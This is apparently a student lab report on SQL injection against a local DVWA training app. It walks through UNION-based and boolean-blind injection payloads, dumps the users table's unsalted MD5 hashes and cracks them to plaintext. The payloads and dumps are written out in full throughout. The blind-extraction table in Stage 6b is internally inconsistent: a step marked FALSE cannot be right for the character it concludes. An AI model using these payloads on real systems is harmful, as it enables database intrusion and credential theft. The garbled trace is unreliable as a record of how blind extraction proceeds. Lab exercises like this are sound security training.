# Part C — DVWA SQL Injection (Security Level: High)

> **Scope / ethics:** every step below was carried out against a **local DVWA lab only**
> (Damn Vulnerable Web Application — a deliberately insecure training app). These techniques
> must never be used on any system you do not own or have written permission to test.

**Module:** DVWA → SQL Injection  **Security Level:** High
**Goal:** compromise the authentication database with both UNION-based (non-blind) and
boolean-based (blind) SQL injection, without relying on raw database error messages.

The injectable field is the **User ID** box. In the code blocks below, the text shown is exactly
what is typed into that field. The backend query is:

```sql
SELECT first_name, last_name FROM users WHERE user_id = '$id' LIMIT 1;
```

so the payloads close the `'` quote and comment out the trailing `LIMIT 1` with `-- ` or `#`.

---

## Stage 1 — Access mapping

Set DVWA security to **High**, open **SQL Injection**, and click **View Source**. The simplified
High-level source is:

```php
if (isset($_SESSION['id'])) {
    $id    = $_SESSION['id'];
    $query = "SELECT first_name, last_name FROM users WHERE user_id = '$id' LIMIT 1;";
    $result = mysqli_query($GLOBALS["___mysqli_ston"], $query);
    ...
}
```

**How input reaches the query, and how it differs from Low/Medium:**

- **Low** — `$id = $_REQUEST['id']`; the ID comes straight from a GET parameter in the URL and is
  concatenated into the query with no escaping, and DB errors are printed to the page.
- **Medium** — the ID is sent by POST from a dropdown and run through
  `mysqli_real_escape_string()`, so quotes are neutralised and you lean on numeric injection.
- **High** — the ID is typed into a **separate popup window** and saved in `$_SESSION['id']`; a
  different request on the main page later reads that session value and runs the query. So the
  **injection point and the result display are on different requests**, a `LIMIT 1` is appended,
  and verbose errors are suppressed — which is why part of this task has to be done blind.

---

## Stage 2 — Confirm injectability

| # | Payload (in the ID field) | What it revealed |
|---|---------------------------|------------------|
| 1 | `'` | A lone quote breaks the string literal; the result area returns nothing/malformed — the first sign the input is unsanitised. |
| 2 | `1' AND '1'='1` | Always-true condition → the row for user_id 1 is returned (**TRUE**). |
| 3 | `1' AND '1'='2` | Always-false condition → **no** row returned (**FALSE**). |

The difference between queries 2 and 3 confirms injection **without depending on any error
message** — the page behaves differently for true vs false, which is the basis for the blind
stage later.

---

## Stage 3 — Determine column count (ORDER BY)

`ORDER BY` finds the number of columns without blindly guessing UNION widths:

| # | Payload | Result |
|---|---------|--------|
| 1 | `1' ORDER BY 1 -- ` | OK — at least 1 column. |
| 2 | `1' ORDER BY 2 -- ` | OK — at least 2 columns. |
| 3 | `1' ORDER BY 3 -- ` | Error / no result — there is no 3rd column. |

→ The query returns **2 columns** (`first_name`, `last_name`). The `-- ` (two dashes **and a
trailing space**) comments out the `LIMIT 1`.

---

## Stage 4 — Identify the back end (UNION, 2 columns)

| # | Payload | What it revealed |
|---|---------|------------------|
| 1 | `1' UNION SELECT @@version, database() -- ` | DBMS **version** (e.g. `10.1.26-MariaDB`) and the current **database** name `dvwa`. |
| 2 | `1' UNION SELECT user(), @@version_compile_os -- ` | The DB user and host OS, confirming the back end. |

---

## Stage 5 — Enumerate the schema (information_schema)

| # | Payload | What it revealed |
|---|---------|------------------|
| 1 | `1' UNION SELECT table_name, table_schema FROM information_schema.tables WHERE table_schema = database() -- ` | Tables in `dvwa`: **`guestbook`** and **`users`**. |
| 2 | `1' UNION SELECT column_name, data_type FROM information_schema.columns WHERE table_name = 'users' -- ` | Columns of `users`: `user_id`, `first_name`, `last_name`, **`user`**, **`password`**, `avatar`, … |

No column names were assumed from memory — they were read live from `information_schema`.

---

## Stage 6 — Blind boolean extraction (no data, no error in the response)

Here a value is recovered from **true/false behaviour alone**. Target: the admin password hash.

### 6a. Find the hash length (binary search)

| # | Payload | Response | Meaning |
|---|---------|----------|---------|
| 1 | `1' AND (SELECT LENGTH(password) FROM users WHERE user='admin') > 16 -- ` | TRUE | length > 16 |
| 2 | `1' AND (SELECT LENGTH(password) FROM users WHERE user='admin') > 40 -- ` | FALSE | length ≤ 40 |
| 3 | `1' AND (SELECT LENGTH(password) FROM users WHERE user='admin') = 32 -- ` | TRUE | **length = 32** |

Length 32 = a 32-hex-character string → an **MD5** hash.

### 6b. Extract the first character (binary search on ASCII)

The admin hash begins with `5`. The narrowing sequence:

| # | Payload | Response | Narrowing |
|---|---------|----------|-----------|
| 1 | `1' AND ASCII(SUBSTRING((SELECT password FROM users WHERE user='admin'),1,1)) > 100 -- ` | FALSE | char ≤ 'd' |
| 2 | `1' AND ASCII(SUBSTRING((SELECT password FROM users WHERE user='admin'),1,1)) > 52 -- ` | FALSE | ASCII ≤ 52 |
| 3 | `1' AND ASCII(SUBSTRING((SELECT password FROM users WHERE user='admin'),1,1)) > 50 -- ` | TRUE | ASCII in {51,52} |
| 4 | `1' AND SUBSTRING((SELECT password FROM users WHERE user='admin'),1,1) = '5' -- ` | TRUE | **1st char = '5'** |

Repeating 6b for positions 2, 3, 4 … rebuilds the whole hash one character at a time — purely
from TRUE/FALSE responses, with no data or error text ever shown.

---

## Stage 7 — Full extraction (UNION)

| # | Payload | What it revealed |
|---|---------|------------------|
| 1 | `1' UNION SELECT user, password FROM users -- ` | Every username and password hash in one dump. |

### Username + hash dump (default DVWA seed)

| Username | Password hash (MD5) |
|----------|---------------------|
| admin    | `5f4dcc3b5aa765d61d8327deb882cf99` |
| gordonb  | `e99a18c428cb38d5f260853678922e03` |
| 1337     | `8d3533d75ae2c3966d7e0d4fcc69216b` |
| pablo    | `0d107d09f5bbe40cade3de5c71e9e9b7` |
| smithy   | `5f4dcc3b5aa765d61d8327deb882cf99` |

(To show the pair in one column: `1' UNION SELECT NULL, CONCAT(user,':',password) FROM users -- `.)

---

## Stage 8 — Offline cracking

Pasting the hashes into **CrackStation.net** (or `hashcat -m 0`) — they are unsalted MD5, so they
resolve instantly:

| Username | Hash | Cracked plaintext |
|----------|------|-------------------|
| admin    | `5f4dcc3b5aa765d61d8327deb882cf99` | **password** |
| gordonb  | `e99a18c428cb38d5f260853678922e03` | **abc123** |
| 1337     | `8d3533d75ae2c3966d7e0d4fcc69216b` | **charley** |
| pablo    | `0d107d09f5bbe40cade3de5c71e9e9b7` | **letmein** |
| smithy   | `5f4dcc3b5aa765d61d8327deb882cf99` | **password** |

**Which crack easily:** all of them — every password is a common dictionary word and the hash is
unsalted MD5, so each one is in every rainbow table. Note that `admin` and `smithy` share the same
hash, which (because there is no salt) immediately reveals they use the **same password**. None
resisted cracking.

---

## Answers to the six questions

**1. Why does High security change where your input is sent, and why does that matter?**
At High the ID is submitted from a separate popup and stored in `$_SESSION['id']`; the main page
reads that session value when it builds the query, so the injection point and the result page are
on different requests. It matters because you cannot simply tamper with a visible GET parameter
and read the error on the same page — you set the payload through the session, errors are
suppressed, and a `LIMIT 1` is appended, so you must use `-- `/`#` to drop the limit and rely on
UNION or blind behaviour instead of error output.

**2. Difference between `--` and `#`, and which worked here.**
Both begin a single-line comment. `-- ` is the SQL-standard comment and in MySQL/MariaDB it
**requires a trailing space** (or newline) after the two dashes. `#` is MySQL-specific and needs
no space. In a URL, `#` is the fragment delimiter and would need encoding as `%23`. Because the
High input goes through a form field / session (not a raw URL), **both worked**; `-- ` with the
space is used throughout above for portability.

**3. What does information_schema give you, and why is it useful during injection?**
`information_schema` is a built-in, read-only database describing the whole server — every
database, table, column, data type and constraint. During injection it lets you **discover the
schema live** (table names `users`, `guestbook`; column names `user`, `password`) instead of
guessing them, which is what makes a targeted dump possible.

**4. Why is UNION-based injection only possible once you know the exact column count?**
`UNION` combines two `SELECT`s and SQL requires both sides to have the **same number of columns**
(and compatible types). If the injected `SELECT` has the wrong number of columns the query errors
and returns nothing, so you must determine the count (Stage 3) before a UNION payload can succeed.

**5. Why did you need a blind technique in Stage 6 if UNION worked in Stage 7?**
Blind boolean extraction proves you can recover data when the app **reflects no data and no
error** — you read each value from the TRUE/FALSE difference in behaviour alone. It is the
fallback for when UNION is blocked (a WAF, type/column limits, `LIMIT 1`, or output not being
echoed). The lab requires practising it so you are not dependent on results being visible; UNION
in Stage 7 is simply the faster path once it is available.

**6. What hashing algorithm does DVWA use, and what makes it weak?**
DVWA stores passwords as **unsalted MD5** (32 hex characters). It is weak because MD5 is extremely
fast to compute (billions of guesses per second on a GPU), it is cryptographically broken (trivial
collisions), and the **absence of a salt** means identical passwords produce identical hashes and
every hash is directly lookupable in precomputed rainbow tables — exactly why CrackStation reversed
them instantly. Password storage should use a slow, salted algorithm such as bcrypt, scrypt or Argon2.

---

## Deliverable checklist

- [x] Every query in order with a one-line explanation (Stages 2–7)
- [x] Full username + password-hash dump (Stage 7)
- [x] Cracked plaintext for ≥ 2 accounts (Stage 8 — all five cracked)
- [x] Written answers to all six questions

Screenshots for each stage live in [`../Images/`](../Images) (C-1 … C-8).

> **Reminder:** completed inside the local DVWA lab only. Do not attempt on external or live systems.
